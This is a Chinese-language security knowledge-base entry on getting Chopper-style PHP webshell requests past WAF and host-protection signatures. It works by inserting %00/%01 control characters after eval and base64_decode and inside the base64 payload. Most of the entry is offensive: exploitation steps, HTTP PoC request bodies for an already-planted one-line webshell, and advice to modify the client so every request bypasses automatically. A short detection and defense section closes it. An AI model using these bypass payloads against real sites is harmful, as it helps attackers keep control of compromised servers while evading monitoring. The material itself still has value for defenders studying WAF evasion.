---
id: web-php-rce-webshell-request-control-char-waf-sample-bypass
title: 菜刀类 webshell 请求插入 %00/%01 控制字符绕过 WAF 样本特征：eval 与括号间、base64 串内插字符使样本匹配失配而 PHP 仍执行
type: scenario
domain: web
path: web/php/rce
technique: chopper-request-control-char-waf-sample-bypass
tags:
- php
- webshell
- waf-bypass
- chopper
- traffic-evasion
- control-character
- sample-signature
- base64
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1531
  verified_at: '2026-12-22T12:53:44+08:00'
  notes: 已对照原文核对：eval/base64_decode 与左括号间插 %00、base64 串内 %2B 前及 MC 后插 %01 的实测过程与最终请求体与原文一致；另一主机防护对 eval 前插任意 urlencode 字符即放行的描述一致；产品名已匿名化；原文图片为空链接未能核对截图，PoC 最小示意经 base64_decode 非严格模式推演成立；已补充 PHP 版本对控制字符容忍差异的边界说明。
url: /docs/web/php/rce/web-php-rce-webshell-request-control-char-waf-sample-bypass/
draft: false
kb_aliases:
- 菜刀样本绕过 WAF
- webshell 请求插入控制字符绕过
- eval%00 绕过 WAF
- base64 串插入 %01 绕过
- 菜刀流量特征绕过
- webshell 样本特征绕过
- 插空字符绕过 webshell 检测
---

## 一句话结论

WAF/主机防护对 webshell 连接的拦截多基于菜刀类客户端的样本特征；在请求的 POST 参数值里插入 URL 编码的控制字符——`eval` 与 `(` 之间插 `%00`、`base64_decode` 与 `(` 之间插 `%00`、base64 串内 `%2B` 前插 `%01`——即可让样本匹配失配而放行，PHP 侧仍正常解析执行并解码出原载荷。

## 原理

- **检测对象是"菜刀样本"**：菜刀类客户端连接 `<?php @eval($_POST['<密码>']);?>` 时，POST 体形如 `a=@eval%01(base64_decode($_POST[z0]));&z0=<base64>`（其中 `%01` 是客户端自带的混淆字符）。WAF 把这一整套请求特征（`@eval…(base64_decode($_POST[z0]))` 的形态、以及 z0 的固定前缀/解码后代码）纳入样本规则，命中即拦截。
- **插字符让样本失配**：原文测试中 `@eval%01(base64_decode($_POST[z0]));` 被拦（说明规则原样照搬了菜刀样本）；把 `eval` 与 `(` 之间改成 `%00`、`base64_decode` 与 `(` 之间也插 `%00` 后不再被拦。对 z0 的 base64 串按每 3 个字符逐段 fuzz，发现在 `%2B`（即 `+`）前插入 `%01` 后不再被拦。结论：防护只按原样样本匹配，把 `%01`/`%00` 这类"空字符"插对位置即可绕过。
- **为什么 PHP 侧不受影响**：
  - `%00`/`%01` 经 URL 解码后是控制字节，原文实测 `@eval\0(base64_decode\0($_POST[z0]));` 这种写法在目标 PHP 环境仍被解析执行（插入点不改变代码语义）；
  - base64 串中插入的 0x01 不在 base64 字母表内，`base64_decode` 默认非严格模式会跳过非法字符，解码结果与未插入时一致（原文对 `MC` 后、`%2B` 前两处插入点做过实测）。
- **主机防护同理**：另一款主机防护软件对菜刀请求直接判定为样本类型（`"AttackType":"Caidao webshell"`），在 `eval` 函数前插入任意 urlencode 的字符即可绕过——判据同样是请求原文的样本特征，而不是语义。
- **为什么成立**：检测端做的是字符串/正则层面的样本匹配，不还原 PHP 语义；执行端（PHP 解析器 + 非严格 `base64_decode`）对这些插入字符是容忍的，二者对同一段字节的理解不一致，造成检测与执行的差异。

## 触发条件

- 目标 PHP 站点已植入一句话木马（`<?php @eval($_POST['<密码>']);?>` 一类），攻击者使用菜刀类客户端连接；
- 防护为基于请求样本特征的 WAF 或主机防护（原文实测：某云 WAF、某主机防护软件）；
- 攻击者能手工构造或修改 POST 请求体（或按同样规则改客户端）。

## 利用步骤

1. 基线：默认菜刀连接，确认请求被拦（原文中整段 `@eval%01(base64_decode($_POST[z0]));` 与 z0 的 base64 均被拦）。
2. 拆段定位：分别测试 `@eval%01(base64_decode($_POST[z0]));` 的各段，发现 `eval%01(` 被拦（原样照搬样本规则）。
3. 在 `eval` 与 `(` 之间、`base64_decode` 与 `(` 之间插 `%00`：`@eval%00(base64_decode%00($_POST[z0]));`。
4. 对 z0 的 base64 串按 3 字符一组 fuzz，定位在 `%2B` 前插入 `%01` 后不再被拦；原文样本里另一处稳定插入点是 `MC` 之后的 `%01Ip`。
5. 发送最终请求（见 PoC），确认 webshell 功能（列目录/执行命令）正常。
6. 主机防护场景：在 `eval` 前插入任意 urlencode 字符即可。
7. 图省事可按同样的插入规则改菜刀类客户端，使每个请求自动带插入字符。

## PoC

```http
POST /shell.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

# 原始（被拦截）
a=@eval%01(base64_decode($_POST[z0]));&z0=QGluaV9zZXQoImRpc3BsYXlfZXJyb3JzIiwiMCIp...

# 绕过：eval/base64_decode 与左括号之间插 %00；z0 的 base64 中 MC 后与 %2B 前插 %01
a=@eval%00(base64_decode%00($_POST[z0]));&z0=QGluaV9zZXQoImRpc3BsYXlfZXJyb3JzIiwiMC%01IpO0BzZXRfdGltZV9saW1pdCgwKTt...%01%2BfCIp...
```

最小等价示意（z0 用 `base64("phpinfo();")`，串中插一个 `%01`，`base64_decode` 会忽略它）：

```http
a=@eval%00(base64_decode%00($_POST[z0]));&z0=cGhwaW5m%01bygpOw==
```

## 变体与关联

- 变体：只需改一处也可生效的场合（主机防护对 `eval` 前的任意 urlencode 字符都放行）可只插一个字符；
- 变体：按同样规则改客户端源码，把插入字符写进菜刀类客户端的请求模板，后续连接自动绕过；
- 关联：[[defense-forensics-chopper-php-webshell-eval-base64-traffic]]（菜刀 PHP 流量解析，`@eval%01(` 与 z0 base64 的原始形态）；[[pentest-c2-webshell-mass-parameter-flood-waf-bypass]]（同属 webshell 流量绕 WAF 的不同手法：参数洪水）；[[web-php-rce-assert-oneshell-request-waf-callback-base64-bypass]]（请求级 WAF 特征消除的另一条路线：改马而不是改请求）；
- 边界：WAF 规则更新（补入容忍控制字符的正则、或解码 base64 后再匹配）后插入点可能失效，需重新 fuzz；原文未给出各 WAF 的具体规则，插入点是按实测命中得出的；
- 边界：PHP 侧对控制字符的容忍依赖版本——较旧版本 PHP 对 eval 代码中的 `%01`/`%00` 这类控制字符仅告警并跳过、脚本继续执行，高版本 PHP 会直接报解析错误（届时请求侧插入需改回仅保留 base64 串内的非法字符）；

## 检测与防御

- WAF 先对请求体做 URL 解码并把控制字符归一化/剥离后再匹配，或按语义还原（解码 base64 后匹配）而不是只匹配原始样本串；
- 对 `eval`/`base64_decode` 与左括号之间出现控制字符的请求直接告警；
- 检查 base64 参数时标记串内非法字符（非严格 `base64_decode` 会忽略它们，WAF 也应同样识别并告警）；
- 主机侧结合文件查杀与行为监控（webshell 文件 + 异常 PHP 执行），不单靠请求样本特征。
